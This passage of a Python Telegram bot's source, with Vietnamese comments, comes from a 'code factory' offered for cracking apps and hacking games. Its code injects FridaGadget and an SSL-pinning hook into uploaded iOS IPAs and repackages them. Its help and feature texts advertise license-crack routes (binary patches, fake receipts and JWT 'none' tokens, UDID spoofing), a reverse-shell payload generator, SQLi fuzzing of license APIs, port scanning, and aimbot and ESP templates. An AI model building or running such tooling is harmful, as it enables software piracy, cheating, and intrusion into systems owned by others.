        "language": "lua",
        "target": "none",
        "entry": "menu.lua",
        "code": TEMPLATE_LUA_ROBLOX,
        "libs": [],
    },
    "cs_trainer": {
        "label": "🪟 C# memory trainer",
        "language": "cs",
        "target": "exe",
        "entry": "Trainer.cs",
        "code": TEMPLATE_CS_TRAINER,
        "libs": [],
    },
}


# ═══════════════════════════════════════════════════════════════════════════════
# 15. SENDING HELPERS
# ═══════════════════════════════════════════════════════════════════════════════
MAX_TG_FILE = 49 * 1024 * 1024


async def send_html(chat_id: int, text: str, markup: Optional[InlineKeyboardMarkup] = None) -> None:
    text = text or "…"
    for start in range(0, len(text), 3900):
        chunk = text[start : start + 3900]
        with contextlib.suppress(TelegramBadRequest, Exception):
            await bot.send_message(
                chat_id=chat_id, text=chunk, reply_markup=markup if start == 0 else None,
                disable_web_page_preview=True,
            )


async def send_plain(chat_id: int, text: str, markup: Optional[InlineKeyboardMarkup] = None) -> None:
    text = text or "…"
    for start in range(0, len(text), 3900):
        chunk = text[start : start + 3900]
        with contextlib.suppress(TelegramBadRequest, Exception):
            await bot.send_message(
                chat_id=chat_id, text=chunk, parse_mode=None,
                reply_markup=markup if start == 0 else None,
                disable_web_page_preview=True,
            )


async def send_doc(chat_id: int, path: Path, caption: str = "") -> bool:
    if not path:
        return False
    try:
        path = _safe_workspace_path(path)
    except V89Error as exc:
        log.warning("send_doc từ chối path: %s", exc)
        return False
    if not path.exists() or not path.is_file():
        return False
    size = path.stat().st_size
    if size > MAX_TG_FILE:
        await send_plain(
            chat_id,
            f"⚠️ File {path.name} nặng {human_bytes(size)} — vượt giới hạn 50MB của Telegram.\n"
            "File vẫn nằm trên server, gửi /status để xem đường dẫn.",
        )
        return False
    with contextlib.suppress(Exception):
        await bot.send_document(
            chat_id=chat_id, document=FSInputFile(str(path)),
            caption=truncate(caption, 1000),
        )
        return True
    return False


async def send_text_as_file(chat_id: int, text: str, filename: str, caption: str = "") -> None:
    data = (text or "").encode("utf-8")
    with contextlib.suppress(Exception):
        await bot.send_document(
            chat_id=chat_id,
            document=BufferedInputFile(data, filename=filename),
            caption=truncate(caption, 1000),
        )


# ═══════════════════════════════════════════════════════════════════════════════
# 16. TASK HANDLERS (mỗi loại 1 hàm, retry gọi lại y nguyên)
# ═══════════════════════════════════════════════════════════════════════════════
# ── 2.2 · P3-1: state lưu SQLite ngay trong bot.py (start.py không còn regex) ──
if _PersistentDict is not None:

    class _PathDict(_PersistentDict):  # type: ignore[misc,valid-type]
        """PersistentDict + tự đổi str → Path khi đọc.

        PersistentDict json-hoá Path thành str, đọc lại thô thì UPLOADS[uid].name
        sẽ nổ AttributeError. Subclass này vá đúng chỗ đó và VẪN ghi xuống SQLite
        (bản 2.2 đầu tay kế thừa nhầm `dict` → không persist, ctor nổ → UPLOADS = {}).
        """

        def __getitem__(self, key: Any) -> Any:
            value = super().__getitem__(key)
            return Path(value) if isinstance(value, str) else value

        def get(self, key: Any, default: Any = None) -> Any:
            try:
                return self[key]
            except KeyError:
                return default

else:  # prod_extras thiếu → chạy tạm bằng dict thường, không persist

    class _PathDict(dict):  # type: ignore[no-redef]
        def __init__(self, name: str = ""):
            super().__init__()
            self._name = name
            self._lock = None

        def __getitem__(self, key: Any) -> Any:
            value = super().__getitem__(key)
            return Path(value) if isinstance(value, str) else value

        def get(self, key: Any, default: Any = None) -> Any:
            try:
                return self[key]
            except KeyError:
                return default


def _make_state_dict(name: str) -> dict:
    if _PersistentDict is None:
        return {}
    try:
        os.environ.setdefault("STATE_DB", str(BASE / "state.db"))
        return _PersistentDict(name)
    except Exception as exc:  # noqa: BLE001
        log.warning("không mở được state %s: %s", name, exc)
        return {}


try:
    UPLOADS: Dict[int, Path] = _PathDict("UPLOADS") if _PersistentDict is not None else {}
except Exception:  # pragma: no cover
    UPLOADS = {}
try:
    LAST_RESULT: Dict[int, Dict[str, Any]] = _make_state_dict("LAST_RESULT")
except Exception:  # pragma: no cover
    LAST_RESULT = {}
PERSIST_STATE = bool(_PersistentDict is not None)


def _pick_entry(data: Dict[str, Any], written: List[Path], root: Path) -> str:
    entry = str(data.get("entry") or "").strip()
    if entry:
        with contextlib.suppress(Exception):
            if safe_join(root, entry).exists():
                return entry
    for candidate in written:
        if candidate.suffix in (".cpp", ".c", ".cs", ".go", ".rs", ".py", ".lua", ".swift"):
            return candidate.relative_to(root).as_posix()
    return written[0].relative_to(root).as_posix() if written else "main.cpp"


async def task_code(card: Card, task: Task) -> None:
    p = task.payload
    request = str(p.get("request") or "").strip()
    language = str(p.get("language") or "auto")
    target = str(p.get("target") or "auto")
    do_build = bool(p.get("build", True))

    await card.step(6, "AI đang thiết kế kiến trúc…", f"yêu cầu: {truncate(request, 80)}")
    data = await generate_code(request, language, target)
    name = slugify(str(data.get("name") or "app"))
    root = BUILD_DIR / str(task.user_id) / f"{name}_{int(time.time())}"
    root.mkdir(parents=True, exist_ok=True)
    files = data.get("files") or []
    written = write_files(root, files)
    language = str(data.get("language") or language)
    target = str(data.get("target") or target)
    libs = [str(x) for x in (data.get("libraries") or [])]
    entry = _pick_entry(data, written, root)
    await card.step(
        30, f"đã sinh {len(written)} file · {language} → {target}",
        "file: " + ", ".join(x.relative_to(root).as_posix() for x in written[:6]),
    )

    build: Optional[BuildResult] = None
    compilable = TARGET_ALIASES.get(target.lower(), "none") != "none" or language in (
        "cpp", "c", "c++", "cs", "csharp", "go", "rust", "lua", "python"
    )
    if do_build and compilable:
        attempt = 0
        while True:
            pct = 45 + attempt * 15
            await card.step(pct, "đang biên dịch…", f"vòng build {attempt + 1}")
            build = await compile_project(root, language, target, entry, libs, card)
            if build.ok:
                await card.step(min(88, pct + 20), "biên dịch OK",
                                f"artifact: {build.artifact.name if build.artifact else '—'}")
                break
            if attempt >= CFG.auto_fix_rounds:
                await card.step(min(88, pct + 10), "build vẫn lỗi", "đã hết lượt auto-fix")
                break
            attempt += 1
            await card.step(pct + 6, "AI đang tự sửa lỗi build…", f"auto-fix lần {attempt}")
            data = await fix_code(data, build.log_text, request)
            written = write_files(root, data.get("files") or [])
            entry = _pick_entry(data, written, root)
            libs = [str(x) for x in (data.get("libraries") or libs)]
            language = str(data.get("language") or language)
            target = str(data.get("target") or target)

    # ── giao hàng ────────────────────────────────────────────────────────────
    await card.step(92, "đang đóng gói…")
    zip_file = root.parent / f"{name}_src.zip"
    zip_paths(written, root, zip_file)
    ok = bool(build and build.ok and build.artifact and build.artifact.exists())
    status = "success" if ok else ("source-only" if not compilable else "build-failed")
    record_build(task.user_id, name, language, target, status,
                 str(build.artifact) if ok else "", (build.log_text if build else "")[-3000:])

    notes = str(data.get("notes") or "").strip()
    if ok and build and build.artifact:
        await send_doc(task.chat_id, build.artifact,
                       f"✅ {language} → {build.artifact.suffix} · {human_bytes(build.artifact.stat().st_size)}\n{truncate(notes, 400)}")
    elif compilable and build and not build.ok:
        await send_plain(
            task.chat_id,
            "⚠️ Build không thành công trên server này:\n"
            + truncate(build.log_text, 1200)
            + "\n\nMình gửi source để bạn build trên máy có toolchain phù hợp.",
        )
    await send_doc(task.chat_id, zip_file, f"📦 Source ({len(written)} file)")
    LAST_RESULT[task.user_id] = {"root": str(root), "zip": str(zip_file),
                                 "language": language, "target": target,
                                 "artifact": str(build.artifact) if ok and build else ""}
    if notes:
        await send_plain(task.chat_id, notes)
    await card.finish(f"✅ Xong — {len(written)} file" + (" + build OK" if ok else ""))


async def task_project(card: Card, task: Task) -> None:
    payload = dict(task.payload)
    payload["target"] = "none"
    payload["build"] = False
    task.payload = payload
    await task_code(card, task)


async def task_doc(card: Card, task: Task) -> None:
    request = str(task.payload.get("request") or "")
    await card.step(15, "đang viết tài liệu…")
    text = await generate_doc(request)
    await card.step(80, "đang lưu file…")
    out = user_dir(task.user_id) / f"doc_{int(time.time())}.md"
    out.write_text(text, "utf-8")
    await send_text_as_file(task.chat_id, text, out.name, "📄 Tài liệu (.md)")
    await send_html(task.chat_id, code_block(text, 2500))
    await card.finish("✅ Xong")


async def task_build_upload(card: Card, task: Task) -> None:
    src = Path(str(task.payload.get("path") or ""))
    target = str(task.payload.get("target") or "none")
    if not src.exists():
        raise V89Error("File nguồn không còn trên server (đã bị dọn). Gửi lại file nhé.")
    ext = src.suffix.lower()
    language = {
        ".cpp": "cpp", ".cc": "cpp", ".cxx": "cpp", ".c": "c",
        ".cs": "cs", ".go": "go", ".rs": "rust", ".py": "python",
        ".lua": "lua", ".swift": "swift",
    }.get(ext, "cpp")
    root = BUILD_DIR / str(task.user_id) / f"upload_{int(time.time())}"
    root.mkdir(parents=True, exist_ok=True)
    shutil.copy2(src, root / src.name)
    await card.step(20, f"biên dịch {src.name} → .{target}", f"ngôn ngữ: {language}")
    res = await compile_project(root, language, target, src.name, [], card)
    if res.ok and res.artifact:
        await send_doc(task.chat_id, res.artifact,
                       f"✅ {res.artifact.name} · {human_bytes(res.artifact.stat().st_size)}")
    else:
        await send_plain(task.chat_id, "❌ Build lỗi:\n" + truncate(res.log_text, 2000))
    record_build(task.user_id, src.stem, language, target,
                 "success" if res.ok else "failed",
                 str(res.artifact) if res.ok else "", res.log_text[-3000:])
    await card.finish("✅ Xong" if res.ok else "⚠️ Build lỗi")


async def task_analyze(card: Card, task: Task) -> None:
    mode = str(task.payload.get("mode") or "info")
    path = Path(str(task.payload.get("path") or ""))
    if not path.exists():
        raise V89Error("File không còn trên server. Gửi lại giúp mình.")
    await card.step(20, f"phân tích {path.name}", f"chế độ: {mode}")

    if mode == "info":
        out = await run_blocking(card, binary_info, path)
        await send_html(task.chat_id, out)
    elif mode == "secrets":
        data = await run_blocking(card, path.read_bytes)
        found = await run_blocking(card, hunt_secrets, data)
        out = format_secrets(found, path.name)
        await send_html(task.chat_id, out)
        if found:
            dump = json.dumps(found, ensure_ascii=False, indent=2)
            await send_text_as_file(task.chat_id, dump, f"{path.stem}_secrets.json", "🔑 Secrets JSON")
    elif mode == "strings":
        data = await run_blocking(card, path.read_bytes)
        rows = await run_blocking(card, extract_strings, data, 6, 800)
        text = "\n".join(rows)
        await send_text_as_file(task.chat_id, text, f"{path.stem}_strings.txt",
                                f"🔤 {len(rows)} strings")
        await send_html(task.chat_id, code_block(text, 1500))
    elif mode == "unpack":
        res = await run_blocking(card, unpack_ipa, path, user_dir(task.user_id) / "unpacked")
        if res.get("binary"):
            # KHÔNG ghi đè UPLOADS — giữ IPA gốc để autocrack/probe dùng lại.
            # binary đã unpack lưu riêng trong LAST_RESULT.
            with contextlib.suppress(Exception):
                LAST_RESULT[task.user_id] = {
                    "unpacked_binary": str(res["binary"]),
                    "unpacked_app": str(res.get("app") or ""),
                    "source_ipa": str(path),
                }
            await send_html(
                task.chat_id,
                f"✅ Giải nén xong ({res['files']} entry)\n"
                f"📱 app: <code>{html_escape(str(res['app']))}</code>\n"
                f"⚙️ binary: <code>{html_escape(str(res['binary']))}</code>\n\n"
                "Giờ dùng /info, /secrets, /strings để soi tiếp.",
            )
        else:
            await send_plain(task.chat_id, "Không tìm thấy binary Mach-O trong IPA.")
    await card.finish("✅ Xong")


async def task_frida_inject(card: Card, task: Task) -> None:
    ipa = Path(str(task.payload.get("path") or ""))
    if not ipa.exists():
        raise V89Error("IPA không còn trên server.")
    await card.step(15, "tải FridaGadget…")
    gadget = await ensure_frida_gadget(card)
    if not gadget:
        raise V89Error("Không tải được FridaGadget (mạng server bị chặn GitHub).")
    await card.step(45, "inject vào app bundle…")
    res = await run_blocking(card, unpack_ipa, ipa, user_dir(task.user_id) / "unpacked")
    if not res.get("binary") or not res.get("app"):
        raise V89Error("IPA không hợp lệ (thiếu Payload/*.app).")
    app_dir = Path(res["app"])
    fw = app_dir / "Frameworks"
    fw.mkdir(parents=True, exist_ok=True)
    shutil.copy2(gadget, fw / "FridaGadget.dylib")
    script = app_dir / "v89_hook.js"
    script.write_text(FRIDA_SSL, "utf-8")
    if HAS_LIEF:
        try:
            binary = lief.parse(str(res["binary"]))
            binary.add_library("@executable_path/Frameworks/FridaGadget.dylib")
            binary.write(str(res["binary"]))
            await card.log("đã thêm load command FridaGadget")
        except Exception as exc:  # noqa: BLE001
            await card.log(f"lief lỗi: {truncate(str(exc), 120)}")
    else:
        await card.log("thiếu lief → bạn tự thêm load command bằng Azule/insert_dylib")
    out = user_dir(task.user_id) / f"frida_{int(time.time())}.ipa"
    payload_dir = app_dir.parent
    with zipfile.ZipFile(out, "w", zipfile.ZIP_STORED) as zf:
        for item in payload_dir.rglob("*"):
            if item.is_file():
                zf.write(item, item.relative_to(payload_dir.parent).as_posix())
    await send_doc(task.chat_id, out, "💉 IPA đã inject FridaGadget + hook SSL")
    await card.finish("✅ Xong")


KIND_HANDLERS: Dict[str, Callable[[Card, Task], Awaitable[None]]] = {
    "code": task_code,
    "project": task_project,
    "doc": task_doc,
    "build_upload": task_build_upload,
    "analyze": task_analyze,
    "frida_inject": task_frida_inject,
}


async def launch(
    chat_id: int, user_id: int, title: str, kind: str, payload: Dict[str, Any]
) -> None:
    handler = KIND_HANDLERS.get(kind)
    if handler is None:
        raise V89Error(f"loại task lạ: {kind}")
    await start_task(chat_id, user_id, title, kind, payload, handler)


# ═══════════════════════════════════════════════════════════════════════════════
# 17. FSM STATES
# ═══════════════════════════════════════════════════════════════════════════════
class MenuFlow(StatesGroup):
    request = State()


class CodeFlow(StatesGroup):
    request = State()
    language = State()
    target = State()


class ProjectFlow(StatesGroup):
    request = State()


class DocFlow(StatesGroup):
    request = State()


class PatchFlow(StatesGroup):
    offset = State()
    data = State()


class HookFlow(StatesGroup):
    cls = State()
    method = State()


class AsmFlow(StatesGroup):
    code = State()


# ═══════════════════════════════════════════════════════════════════════════════
# 18. TEXTS / KEYBOARDS
# ═══════════════════════════════════════════════════════════════════════════════
FEATURES_TEXT = """<b>🏭 V89 CODE FACTORY {ver} — FULL MERGE</b>

<b>I. GIAO DIỆN ĐỘNG</b>
01 Menu Builder — "tạo menu có nút Aimbot và ESP" → dựng menu thật
02 Progress realtime — thanh % + Hủy / Thử lại / Log
03 Callback router động — nút AI tạo vẫn bấm được sau restart
04 FSM wizard — luồng hỏi đáp nhiều bước

<b>II. CODE &amp; BIÊN DỊCH</b>
05 Code gen 10 ngôn ngữ (C++/C#/Lua/Swift/Rust/Go/Py/JS/Java/PHP)
06 Compile 1 chạm → .exe / .dll / .so / .jar
07 Auto-fix — build lỗi thì AI đọc stderr tự sửa (2 vòng)
08 Project scaffolder — sinh cả dự án nhiều file + README
09 Doc factory — README / API doc / tài liệu
10 Snippet vault — lưu &amp; lấy lại code

<b>III. TOOL KỸ THUẬT</b>
11 Binary inspector — Mach-O / ELF / PE / IPA / APK
12 Secret hunter — URL, API key, Firebase, JWT
13 Static patcher — vá byte có kiểm tra expect
14 Disasm / Asm — capstone + keystone
15 Frida studio — SSL, JB check, dump, hook + 4 script DRM mới
16 Game templates — ESP C++, Lua Roblox, C# trainer

<b>IV. HẠ TẦNG</b>
17 Task registry — chạy nền, hủy, retry, log
18 Multi-LLM failover + healthcheck

<b>V. LỆNH BẢN CŨ — ĐÃ PORT ĐỦ 19</b>
<b>Reverse IPA:</b> /crack_static /inject_frida /patch_key /extract_api
<b>Gate riêng:</b> /owngate (chèn OWNGate + config + ký lại) · /gatecfg · /owngate help
/frida_rc /frida_time /frida_full /frida_json
<b>Nhà máy:</b> /make_mod /pack /integrate /imagine /fuzz /firestore
<b>RAG &amp; tiện ích:</b> /learn_repo /forget_repo /list_skills /mode /download

<b>VI. ENGINE HACK GAME &amp; TOOL MẠNG (mới)</b>
/game &lt;tên game&gt; [esp|dll|aimbot|trainer|lua] — khung ESP/Trainer + scanner offset
/mem &lt;process&gt; [module] — bộ tool đọc/ghi memory (Cheat Engine style)
/crack_sop — SOP crack 5 lớp tự động (unpack → secrets → patch → Firestore/mock → Frida)
/scan &lt;host&gt; [ports] — quét TCP port
/fuzz &lt;url&gt; &lt;param&gt; — fuzz API license (SQLi / bypass)
/revshell &lt;lhost&gt; &lt;lport&gt; — payload reverse shell + listener
/script &lt;mô tả&gt; — AI viết script rồi chạy, tự pip install
/deb &lt;pkg&gt; &lt;file&gt; — đóng gói .deb (iphoneos-arm)

<b>VII. AGENT + RAG</b>
/agent &lt;nhiệm vụ&gt; — agent tự gọi 27 tool (shell, memory, patch, frida, scan…)
/shell /ls /sym — gọi thẳng tool shell / list_files / search_symbol
/rag &lt;từ khóa&gt; · /migrate — tra ký ức ChromaDB · migrate memory.db cũ
RAG: <code>bot_memory</code> + <code>skill_memory</code> (ChromaDB, fallback SQLite vector)

Gõ /start để mở menu, hoặc chat thẳng bằng tiếng Việt.""".replace("{ver}", VERSION)


MAIN_KB = InlineKeyboardMarkup(
    inline_keyboard=[
        [
            InlineKeyboardButton(text="🎛 Tạo menu", callback_data="act:menu"),
            InlineKeyboardButton(text="💻 Viết code", callback_data="act:code"),
        ],
        [
            InlineKeyboardButton(text="📦 Dự án", callback_data="act:project"),
            InlineKeyboardButton(text="📄 Tài liệu", callback_data="act:doc"),
        ],
        [
            InlineKeyboardButton(text="🧰 Template hack game", callback_data="act:tpl"),
            InlineKeyboardButton(text="🧠 Toolchain", callback_data="act:toolchains"),
        ],
        [
            InlineKeyboardButton(text="🔬 File tools", callback_data="act:filetools"),
            InlineKeyboardButton(text="📜 Frida", callback_data="act:frida"),
        ],
        [
            InlineKeyboardButton(text="🗂 Snippets", callback_data="act:snippets"),
            InlineKeyboardButton(text="❓ Tính năng", callback_data="act:features"),
        ],
    ]
)


# ═══════════════════════════════════════════════════════════════════════════════
# 19. COMMANDS — khởi động & menu
# ═══════════════════════════════════════════════════════════════════════════════
WELCOME = """🏭 <b>V89 CODE FACTORY {ver}</b>
<i>Nhà máy sinh code + biên dịch + reverse tool</i>

Mình làm được ngay:
▸ “tạo menu có nút Aimbot và ESP” → bot dựng menu thật
▸ “viết tool đọc memory game, xuất .exe” → code + build luôn
▸ /game Liên Quân esp → khung ESP + scanner offset + README
▸ /agent quét port 10.0.0.5 rồi fuzz /api/verify → agent tự chạy tool
▸ /crack_sop → crack 5 lớp tự động trên IPA đang giữ
▸ /learn_repo owner/repo → nạp repo vào RAG để agent tra cứu

Gõ thẳng câu lệnh, hoặc bấm nút bên dưới 👇""".replace("{ver}", VERSION)


@dp.message(CommandStart())
async def cmd_start(message: Message) -> None:
    await send_html(message.chat.id, WELCOME, MAIN_KB)


@dp.message(Command("help", "features"))
async def cmd_help(message: Message) -> None:
    # ── [AGENT-MODE] /help 4 nhóm (22 lệnh ẩn + 7 đường crack) ───────────────
    help_text = (
        "🤖 <b>VipBotAI — dùng tự nhiên</b>\n\n"
        "1️⃣ <b>NHẮN TỰ NHIÊN</b> (khuyên dùng, không cần lệnh):\n"
        "   • \"dịch ngược app.ipa\" → agent analyze → hỏi 7 đường → chọn → patch\n"
        "   • \"viết script tính fib\" → agent viết file + chạy python\n"
        "   • \"soi file data.csv\" → đọc + phân tích\n"
        "   • \"debug lỗi này: &lt;paste&gt;\" → fix\n"
        "   • \"nhớ tôi thích ngắn gọn\" → lưu ký ức\n"
        "   • \"dừng lại\" / \"ẩn suy nghĩ\"\n\n"
        "2️⃣ <b>7 ĐƯỜNG CRACK</b> (agent tự chạy qua re_patch):\n"
        "   1. Patch on-device (mov w0,#1; ret) — patched.ipa\n"
        "   2. Frida hook (Interceptor.attach) — hook.js\n"
        "   3. Bypass remote (hook NSURLSession) — bypass_remote.js\n"
        "   4. Fake receipt / JWT — mock_addon.py hoặc jwt_none.js\n"
        "   5. Keychain mock — keychain_mock.js\n"
        "   6. UDID spoof — udid_spoof.js\n"
        "   7. Chỉ xem báo cáo\n\n"
        "3️⃣ <b>LỆNH ẨN</b> (vẫn gõ tay được):\n"
        "   Workspace: /ls /shell /script /code /build /download /deb /project "
        "/doc /snippets /toolchains /pack /scan /revshell /info\n"
        "   Memory: /rag /learn_repo /forget_repo /list_skills /migrate\n"
        "   Sys: /mode /selfadd /selfmods /selfrm /selfrestart /smart\n\n"
        "4️⃣ <b>CỨU HỘ</b>: /cancel (dừng agent) · /clear (xoá lịch sử)"
    )
    await send_html(message.chat.id, help_text)


@dp.message(Command("toolchains"))
async def cmd_toolchains(message: Message) -> None:
    lines = ["<b>🧠 Toolchain trên server</b>\n"]
    for tool in detect_toolchains():
        mark = "✅" if tool.cmd else "❌"
        lines.append(f"{mark} <b>{tool.label}</b> → {tool.outputs}")
        if not tool.cmd:
            lines.append(f"     <i>{tool.hint}</i>")
    lines.append(f"\n📍 Build dir: <code>{BUILD_DIR}</code>")
    await send_html(message.chat.id, "\n".join(lines))


@dp.message(Command("models"))
async def cmd_models(message: Message) -> None:
    providers = get_providers()
    if not providers:
        return await send_html(
            message.chat.id,
            "Chưa có LLM key nào. Thêm vào <code>.env</code>:\n"
            "<code>GEMINI_API_KEY=…</code>\n<code>GROQ_API_KEY=…</code>\n"
            "<code>DEEPSEEK_KEY=…</code>\n<code>OPENROUTER_KEY=…</code>",
        )
    rows = [f"• <b>{p.name}</b> — <code>{p.model}</code>" for p in providers]
    msg = "<b>🤖 LLM providers (failover theo thứ tự)</b>\n" + "\n".join(rows)
    # ── [VIP-INTEGRATION] thêm bảng tier của llm.py ──────────────────────────
    if vip_llm is not None:
        with contextlib.suppress(Exception):
            vrows = vip_llm.models_status()
            if vrows:
                msg += "\n\n<b>VIP tiers (llm.py)</b>"
                for r in vrows[:24]:
                    msg += (f"\n• {html_escape(r['name'])} "
                            f"[{html_escape(r['tier'])}] <code>{html_escape(r['model'])}</code>")
    await send_html(message.chat.id, msg)


@dp.message(Command("test_api"))
async def cmd_test_api(message: Message) -> None:
    providers = get_providers()
    if not providers:
        return await send_html(message.chat.id, "Không có key nào để test.")
    status = await bot.send_message(message.chat.id, "⏳ Đang ping từng provider…")
    results: List[str] = []
    for p in providers:
        try:
            async with httpx.AsyncClient(timeout=20) as client:
                resp = await client.post(
                    p.url,
                    headers={"Authorization": f"Bearer {p.key}", "Content-Type": "application/json"},
                    json={"model": p.model, "messages": [{"role": "user", "content": "ping"}], "max_tokens": 4},
                )
            results.append(f"{'✅' if resp.status_code == 200 else '❌'} {p.name}: HTTP {resp.status_code}")
        except Exception as exc:  # noqa: BLE001
            results.append(f"❌ {p.name}: {type(exc).__name__}")
    with contextlib.suppress(Exception):
        await bot.edit_message_text(message.chat.id, status.message_id, "\n".join(results))


# ── menu builder ─────────────────────────────────────────────────────────────
@dp.message(Command("menu"))
async def cmd_menu(message: Message, command: CommandObject, state: FSMContext) -> None:
    req = (command.args or "").strip()
    if not req:
        await state.set_state(MenuFlow.request)
        return await send_html(
            message.chat.id,
            "🎛 <b>Menu Builder</b>\nMô tả menu bạn muốn, ví dụ:\n"
            "<i>tạo menu có nút Aimbot, ESP, và link https://t.me/…</i>\n\n/cancel để thoát.",
        )
    await build_menu_now(message, req)


async def build_menu_now(message: Message, request: str) -> None:
    if not llm_available():
        return await send_html(message.chat.id, NO_LLM)
    status = await bot.send_message(message.chat.id, "🎛 Đang dựng menu…")
    try:
        title, body, keyboard = await create_menu(message.from_user.id, request)
        with contextlib.suppress(Exception):
            await bot.delete_message(message.chat.id, status.message_id)
        await bot.send_message(
            message.chat.id,
            f"<b>{html_escape(title)}</b>\n{html_escape(body)}",
            reply_markup=keyboard,
        )
    except Exception as exc:  # noqa: BLE001
        with contextlib.suppress(Exception):
            await bot.edit_message_text(
                message.chat.id, status.message_id, f"❌ {truncate(str(exc), 500)}"
            )


# ── code / project / doc ─────────────────────────────────────────────────────
NO_LLM = (
    "⚠️ Chưa có API key LLM nào.\nThêm vào <code>.env</code> rồi restart:\n"
    "<code>GEMINI_API_KEY=...</code> hoặc <code>GROQ_API_KEY=...</code>\n"
    "Xong gõ /models để kiểm tra."
)


@dp.message(Command("code"))
async def cmd_code(message: Message, command: CommandObject, state: FSMContext) -> None:
    req = (command.args or "").strip()
    if not req:
        await state.set_state(CodeFlow.request)
        return await send_html(
            message.chat.id,
            "💻 <b>Code Factory</b>\nBạn muốn viết gì? (càng rõ càng tốt)\n"
            "Ví dụ: <i>tool C++ đọc memory, hiện overlay ESP, build .exe</i>\n\n/cancel để thoát.",
        )
    if not llm_available():
        return await send_html(message.chat.id, NO_LLM)
    await launch(message.chat.id, message.from_user.id,
                 f"💻 Code: {truncate(req, 40)}", "code",
                 {"request": req, "language": "auto", "target": "auto", "build": True})


@dp.message(Command("project"))
async def cmd_project(message: Message, command: CommandObject, state: FSMContext) -> None:
    req = (command.args or "").strip()
    if not req:
        await state.set_state(ProjectFlow.request)
        return await send_html(
            message.chat.id,
            "📦 <b>Project Scaffolder</b>\nMô tả dự án (stack, chức năng):\n"
            "<i>Flask + SQLite quản lý kho, có API CRUD và template HTML</i>",
        )
    if not llm_available():
        return await send_html(message.chat.id, NO_LLM)
    await launch(message.chat.id, message.from_user.id,
                 "📦 Project", "project", {"request": req})


@dp.message(Command("doc"))
async def cmd_doc(message: Message, command: CommandObject, state: FSMContext) -> None:
    req = (command.args or "").strip()
    if not req:
        await state.set_state(DocFlow.request)
        return await send_html(message.chat.id, "📄 Bạn cần tài liệu gì? (README / API doc / hướng dẫn dùng…)")
    if not llm_available():
        return await send_html(message.chat.id, NO_LLM)
    await launch(message.chat.id, message.from_user.id, "📄 Doc", "doc", {"request": req})


# ── FSM steps ────────────────────────────────────────────────────────────────
@dp.message(MenuFlow.request, F.text, ~F.text.startswith("/"))
async def fsm_menu(message: Message, state: FSMContext) -> None:
    await state.clear()
    await build_menu_now(message, message.text)


@dp.message(CodeFlow.request, F.text, ~F.text.startswith("/"))
async def fsm_code_request(message: Message, state: FSMContext) -> None:
    await state.update_data(request=message.text.strip())
    await state.set_state(CodeFlow.language)
    await send_html(
        message.chat.id,
        "Ngôn ngữ? Gõ: <code>cpp</code> <code>cs</code> <code>python</code> "
        "<code>lua</code> <code>go</code> <code>rust</code> <code>swift</code> hoặc <code>auto</code>",
    )


@dp.message(CodeFlow.language, F.text, ~F.text.startswith("/"))
async def fsm_code_lang(message: Message, state: FSMContext) -> None:
    lang = (message.text or "").strip().lower()
    if lang not in ("cpp", "c", "cs", "csharp", "python", "py", "lua", "go",
                    "rust", "swift", "java", "js", "javascript", "php", "auto"):
        return await send_html(message.chat.id, "❌ Chọn: cpp / cs / python / lua / go / rust / swift / auto")
    await state.update_data(language="python" if lang == "py" else lang)
    await state.set_state(CodeFlow.target)
    await send_html(
        message.chat.id,
        "Đầu ra? <code>exe</code> (Windows) · <code>dll</code> · <code>so</code> "
        "· <code>none</code> (chỉ source) · <code>auto</code>",
    )


@dp.message(CodeFlow.target, F.text, ~F.text.startswith("/"))
async def fsm_code_target(message: Message, state: FSMContext) -> None:
    target = (message.text or "").strip().lower()
    if target not in ("exe", "dll", "so", "none", "auto"):
        return await send_html(message.chat.id, "❌ Chọn: exe / dll / so / none / auto")
    data = await state.get_data()
    await state.clear()
    req = data.get("request") or "tool"
    if not llm_available():
        return await send_html(message.chat.id, NO_LLM)
    await launch(message.chat.id, message.from_user.id,
                 f"💻 Code: {truncate(req, 40)}", "code",
                 {"request": req, "language": data.get("language", "auto"),
                  "target": target, "build": target != "none"})


@dp.message(ProjectFlow.request, F.text, ~F.text.startswith("/"))
async def fsm_project(message: Message, state: FSMContext) -> None:
    await state.clear()
    if not llm_available():
        return await send_html(message.chat.id, NO_LLM)
    await launch(message.chat.id, message.from_user.id, "📦 Project", "project",
                 {"request": message.text.strip()})


@dp.message(DocFlow.request, F.text, ~F.text.startswith("/"))
async def fsm_doc(message: Message, state: FSMContext) -> None:
    await state.clear()
    if not llm_available():
        return await send_html(message.chat.id, NO_LLM)
    await launch(message.chat.id, message.from_user.id, "📄 Doc", "doc",
                 {"request": message.text.strip()})


# ═══════════════════════════════════════════════════════════════════════════════
# 20. FILE TOOLS
# ═══════════════════════════════════════════════════════════════════════════════


def _current_file(user_id: int) -> Optional[Path]:
    path = UPLOADS.get(user_id)
    if path and Path(path).exists():
        return Path(path)
    return None


_CMD_HANDLER_CACHE: Dict[str, Any] = {}


def _cmd_handlers() -> Dict[str, Any]:
    """Map tên lệnh → handler thật đã đăng ký (để router gọi lại lệnh cũ)."""
    if _CMD_HANDLER_CACHE:
        return _CMD_HANDLER_CACHE
    try:
        for h in dp.message.handlers:
            cb = getattr(h, "callback", None)
            if not cb:
                continue
            for f in (getattr(h, "filters", None) or []):
                flt = getattr(f, "callback", f)
                names = getattr(flt, "commands", None)
                if isinstance(names, (set, frozenset, list, tuple)):
                    for n in names:
                        _CMD_HANDLER_CACHE.setdefault(str(n), cb)
    except Exception:  # pragma: no cover - aiogram đổi API thì bỏ qua
        log.exception("không dựng được bảng handler lệnh")
    return _CMD_HANDLER_CACHE


async def _call_cmd(fn: Callable[..., Any], message: Message,
                    name: str, args: str = "") -> Any:
    """Gọi handler cũ, tự chọn 1 hay 2 tham số."""
    n = 2
    try:
        need = [p for p in inspect.signature(fn).parameters.values()
                if p.default is inspect.Parameter.empty]
        n = len(need)
    except (TypeError, ValueError):
        pass
    if n >= 2:
        return await fn(message, _cmdobj(name, args))
    return await fn(message)


async def _need_file(message: Message) -> Optional[Path]:
    path = _current_file(message.from_user.id)
    if not path:
        await send_html(
            message.chat.id,
            "📎 Chưa có file nào. Gửi file lên trước (ipa / apk / zip / binary / source), rồi gõ lại lệnh.",
        )
        return None
    return path


@dp.message(Command("info"))
async def cmd_info(message: Message) -> None:
    path = await _need_file(message)
    if not path:
        return
    await launch(message.chat.id, message.from_user.id, "🔬 Phân tích file", "analyze",
                 {"mode": "info", "path": str(path)})


# [CRACK-REMOVED] @dp.message(Command("apk"))
async def cmd_apk(message: Message, command: CommandObject) -> None:
    """2.1 · mục 17 — soi APK/DEX: manifest, dex, ABI, ELF, packer, secret."""
    raw = (command.args or "").strip()
